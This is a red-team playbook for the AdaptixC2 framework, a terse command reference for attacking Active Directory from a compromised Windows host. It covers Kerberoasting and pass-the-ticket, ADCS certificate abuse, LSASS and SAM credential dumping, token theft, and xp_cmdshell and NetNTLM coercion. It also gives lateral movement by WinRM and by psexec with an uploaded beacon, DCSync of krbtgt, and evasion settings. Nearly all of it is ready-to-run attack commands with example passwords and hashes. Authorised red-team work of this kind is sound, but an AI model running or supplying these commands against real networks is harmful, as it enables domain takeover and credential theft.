# AdaptixC2 — Active Directory playbook

Windows Beacon + Extension-Kit + built-in. No CME / nxc. No `psexec.py` / `smbexec.py`.  
Siblings: [Windows postex](./adaptix-c2-postex-windows.md) · [SOCK remote](./adaptix-c2-socks-remote.md)

```bash
cd Extension-Kit && make
# Client: AxScript → Script manager → Load new → extension-kit.axs
```

Format: `command` · purpose on the `#` line.

---

## P1 — Stabilize + identity

```text
sleep 0
# Interactive. Required before socks / heavy BOF.

getuid
# Built-in token. SYSTEM / user / impersonated?

whoami
# Ext-Kit whoami /all — groups, privileges, integrity. Read Domain Admins / DA-equivalent / operators.

env
# USERDOMAIN, USERDNSDOMAIN, LOGONSERVER, USERNAME.

ipconfig
# Hostname, DNS, local segment.

listdns
# Cached names — DCs, CAs, file servers already resolved.

nslookup _ldap._tcp.dc._msdcs.corp.local
# SRV for DCs if DNS cache is thin.

routeprint
# Which AD sites / subnets this box can already reach.

useridletime
# Human at the keyboard? High idle = safer for noisy UI.
```

---

## P2 — Local map that feeds AD

```text
arp
# L2 neighbors — likely DCs / jump / file servers on this VLAN.

disks
# Where profiles / shares / backups sit.

dir C:\Users
# Who logs in here.

privcheck tokenpriv
# SeImpersonate / SeDebug / SeBackup — potato or dump path.

kerbeus triage
# Tickets already in this session. SYSTEM = all sessions.

kerbeus klist
# Same, verbose. Prefer triage first.
```

---

## P3 — Domain map (LDAP / ADWS)

Point `--dc` at a real DC. Forest-wide `*` + `ntsecuritydescriptor` is BOFHound bait and can break pagination — scoped queries first.

```text
ldapq computers
# Domain computers → TaskManager targets.

ldapsearch "(samaccountname=elena.rossi)" -a samaccountname,memberof,useraccountcontrol,servicePrincipalName --dc dc01.corp.local
# Your foothold: groups, UAC, SPNs.

ldapsearch "(&(objectClass=user)(servicePrincipalName=*))" -a sAMAccountName,servicePrincipalName,memberof --dc dc01.corp.local
# Kerberoast candidates.

ldapsearch "(&(objectCategory=person)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" -a sAMAccountName --dc dc01.corp.local
# AS-REP roastable (DONT_REQ_PREAUTH).

ldapsearch "(&(objectClass=computer)(operatingSystem=*Server*))" -a name,dNSHostName,operatingSystem --dc dc01.corp.local
# Servers for WinRM / SMB later.

ldapsearch "(&(objectClass=computer)(ms-Mcs-AdmPwd=*))" -a name,dNSHostName --dc dc01.corp.local
# Legacy LAPS objects (readable if your token can).

ldapsearch "(objectClass=trustedDomain)" -a name,trustDirection,trustType --dc dc01.corp.local
# Trusts.

adwssearch "(objectclass=user)" -a samaccountname,distinguishedname,memberof --dc dc01.corp.local
# Same class of hunt over ADWS :9389 when LDAP is watched.

adwssearch "(objectClass=pKICertificateTemplate)" -a cn,displayname --dc dc01.corp.local --dn "CN=Configuration,DC=corp,DC=local"
# ADCS templates via ADWS.
```

`--ldaps` on `ldapsearch` when 389 is signed/required. `--dn` to hit Configuration / Schema.

---

## P4 — Kerberos

Roast → crack **on the operator box**. `/ptt` wipes the previous TGT on this session.

```text
kerbeus tgtdeleg
# Usable current-user TGT, no elev (GSS delegate).

kerbeus kerberoasting /spn:HTTP/build-ci-03.corp.local /dc:dc01.corp.local
# One SPN. Not a forest spray.

kerbeus asreproasting /user:svc_helpdesk /dc:dc01.corp.local /domain:CORP.LOCAL
# Preauth-disabled user from P3.

# --- operator ---
hashcat -m 13100 ./tgs.hash /opt/wordlists/rockyou.txt --username
# Kerberoast TGS. AS-REP is 18200.

kerbeus asktgt /user:svc_build_ci /password:'BuildSpring2024!' /domain:CORP.LOCAL /dc:dc01.corp.local /opsec /ptt
# Cleartext → TGT, inject. /opsec mimics real preauth.

kerbeus asktgt /user:svc_build_ci /rc4:FC525C9683E8FE067095BA2DDC1C1666 /domain:CORP.LOCAL /dc:dc01.corp.local /ptt
# NT hash → TGT.

kerbeus asktgt /user:svc_build_ci /aes256:HASH /domain:CORP.LOCAL /dc:dc01.corp.local /opsec /ptt
# AES256 when you have it (quieter than RC4).

kerbeus asktgs /ticket:doIF...BASE64... /service:cifs/jump-fin-02.corp.local,http/build-ci-03.corp.local /dc:dc01.corp.local /opsec /ptt
# TGT → service tickets.

kerbeus s4u /ticket:doIF...BASE64... /service:cifs/jump-fin-02.corp.local /impersonateuser:priya.nair /domain:CORP.LOCAL /dc:dc01.corp.local /ptt
# Constrained delegation (TrustedToAuthForDelegation + msDS-AllowedToDelegateTo).

kerbeus ptt /ticket:doIF...BASE64...
# Inject existing .kirbi.

kerbeus describe /ticket:doIF...BASE64...
# Parse before you inject.

kerbeus dump
# Extract tickets. SYSTEM = all sessions.

kerbeus purge
# Burn tickets before identity swap / exit.
```

---

## P5 — ADCS

```text
certi enum
# CAs + templates. Hunt ESC1/ESC3/ESC15 before requesting.

certi request --ca CORP-CA.corp.local\CORP-CA --template User
# Enroll current context.

certi request --ca CORP-CA.corp.local\CORP-CA --template ESC1 --altname CN=priya.nair,CN=Users,DC=corp,DC=local --alturl tag:microsoft.com,2022-09-14:sid:S-1-5-21-...-1105
# ESC1: SAN as DA. SID in --alturl when the template wants it.

certi request_on_behalf --ca CORP-CA.corp.local\CORP-CA --template ESC3 --target CORP\priya.nair --ea-pfx ./ea.pfx
# ESC3: enroll as target with Enrollment Agent PFX.

certi shadow --target priya.nair
# Write KeyCredentialLink → cert. Needs write on the object.

certi shadow --target priya.nair --clear
# Wipe KeyCredentialLink after you are done.

certi auth --pfx ./priya.pfx --dc dc01.corp.local
# PKINIT + UnPAC-the-hash → TGT + NT. --no-unpac = TGT only.
```

---

## P6 — LAPS / SQL / relay / WebDAV

```text
readlaps -target JUMP-FIN-02 -dc dc01.corp.local
# LAPS for one host if the token can read it. Auto-adds to credentials.

mssql whoami sql-fin-01
# SQL login / mapped user / roles (current token).

mssql info sql-fin-01
# Version, instance.

mssql links sql-fin-01
# Linked servers — hop path.

mssql query sql-fin-01 "SELECT SYSTEM_USER, USER_NAME();"
# One query.

mssql xpcmd sql-fin-01 "whoami"
# xp_cmdshell — enable first only if it is off and you accept the change.

mssql smb sql-fin-01 \\\\10.40.19.88\\loot
# Coerce NetNTLM via xp_dirtree.

relay-informer smb dc01.corp.local
# SMB signing on / off from this logon (no extra creds).

relay-informer ldap dc01.corp.local
# LDAP signing / LDAPS channel binding.

relay-informer http ca.corp.local
# HTTP(S) EPA.

webdav enable
# Local WebDAV client, no elev. For WebDAV coerce / relay paths.

webdav status JUMP-FIN-02,BUILD-CI-03
# Remote WebDAV running?
```

---

## P7 — Creds (soft → dump)

Soft first. Mid-IL `hashdump` / `nanodump` → Access Denied.

```text
credman
# Current-user Credential Manager.

autologon
# Registry autologon.

get-netntlm
# Local SSPI NetNTLM. Little/no network.

lsadump_cache
# DCC2 cached domain logons. SYSTEM.

hashdump
# Local SAM NTLM. Admin.

lsadump_secrets
# LSA secrets — service passwords. SYSTEM.

nanodump
# LSASS minidump. Elevate first.
```

---

## P8 — Token + lateral

Prefer **ticket / token + WinRM** or **SOCK remote**. `jump psexec` / `jump scshell` / `invoke scshell` = SCM — last resort.

```text
token make svc_build_ci 'BuildSpring2024!' CORP.LOCAL 9
# Type 9 ≈ NewCredentials. Following tasks use this token.

token steal 4820
# Steal from PID (ps / Process Browser).

runas-user svc_build_ci 'BuildSpring2024!' CORP.LOCAL "cmd.exe /c whoami /all" -o
# One-shot as user, capture stdout.

quser JUMP-FIN-02
# Sessions on target — runas-session / theft timing.

invoke winrm BUILD-CI-03 "cmd.exe /c whoami & hostname" -t 30000
# Prove the ticket/token over WinRM before loot.

invoke winrm BUILD-CI-03 "cmd.exe /c type C:\\azp\\.token" -t 30000
# Loot without a child agent.

socks start 1080
# Operator tools through this Beacon. ≤4 threads. See adaptix-c2-socks-remote.md.

# --- operator (no CME) ---
proxychains -q wmiexec.py 'CORP/svc_build_ci:BuildSpring2024!@10.40.19.90' whoami
# Single command via WMI.

proxychains -q smbclient //10.40.19.90/C$ -U 'CORP\svc_build_ci%BuildSpring2024!' -c 'get azp\.token loot_azp.token'
# SMB get.

socks stop
# Tear down when the hop is done.

rev2self
# Drop impersonation.
```

Loud (SCM). Skip unless WinRM / SOCK is dead:

```text
upload C:\ops\payloads\svc_beacon.exe C:\ProgramData\Update\svc_beacon.exe
jump psexec -n SensrSvc -b update.exe -s C$ -p C:\Windows JUMP-FIN-02 C:\ProgramData\Update\svc_beacon.exe
link smb 10.40.19.80 pipe_e19a
```

---

## P9 — Domain dominance (rights required)

Needs Replicating Directory Changes / All (or equivalent). Random user → fail + 4662 noise.

```text
dcsync single krbtgt -dc dc01.corp.local
# krbtgt NT + AES → credentials store. Golden later.

dcsync single priya.nair -dc dc01.corp.local --ldaps
# One DA. --ldaps when 389 is watched.

dcsync single priya.nair -dc dc01.corp.local --only-nt
# NT only.

dcsync all -dc dc01.corp.local --only-users --only-nt
# Whole domain. Loud. Prefer single until you need the rest.

kerbeus asktgt /user:krbtgt /aes256:HASH /domain:CORP.LOCAL /dc:dc01.corp.local
# Material from dcsync — do not /ptt a krbtgt TGT on a workstation for fun.

badtakeover "OU=Workstations,DC=corp,DC=local" svc_cache S-1-5-21-...-1104 "CN=priya.nair,CN=Users,DC=corp,DC=local" corp.local
# BadSuccessor dMSA (WS2025+). Needs create-child on the OU.
```

---

## P10 — Exit cold

```text
socks stop
kerbeus purge
rev2self
certi shadow --target priya.nair --clear
# Only if you wrote KeyCredentialLink.

terminate thread
# Kill Beacon thread, leave host process.

profile workingtime 09:00-18:00
# Blend if the agent stays.

profile killdate '31.12.2026 00:00:00'
# Hard stop GMT+0. 0 to clear.
```

---

## Pocket card

| Need | Command |
|---|---|
| Who / groups | `getuid` → `whoami` |
| Tickets | `kerbeus triage` · `kerbeus tgtdeleg` |
| Hosts | `ldapq computers` |
| SPNs | `ldapsearch "(&(objectClass=user)(servicePrincipalName=*))" … --dc` |
| Roast | `kerbeus kerberoasting /spn:…` · `asreproasting /user:…` |
| TGT | `kerbeus asktgt … /opsec /ptt` |
| LAPS | `readlaps -target HOST -dc DC` |
| ADCS | `certi enum` → `request` / `shadow` → `auth` |
| SQL | `mssql whoami` · `links` · `query` |
| Relay | `relay-informer smb` / `ldap` |
| Lateral | `token make` · `invoke winrm` · SOCK (no CME) |
| DCSync | `dcsync single USER -dc DC` |
| Exit | `socks stop` · `kerbeus purge` · `terminate thread` |

---

[Ext-Kit AD-BOF](https://github.com/Adaptix-Framework/Extension-Kit/tree/main/AD-BOF) · [Kerbeus](https://github.com/Adaptix-Framework/Extension-Kit/blob/main/AD-BOF/Kerbeus-BOF/README.md) · [Beacon](https://adaptix-framework.gitbook.io/adaptix-framework/extenders/agents/beacon.md)
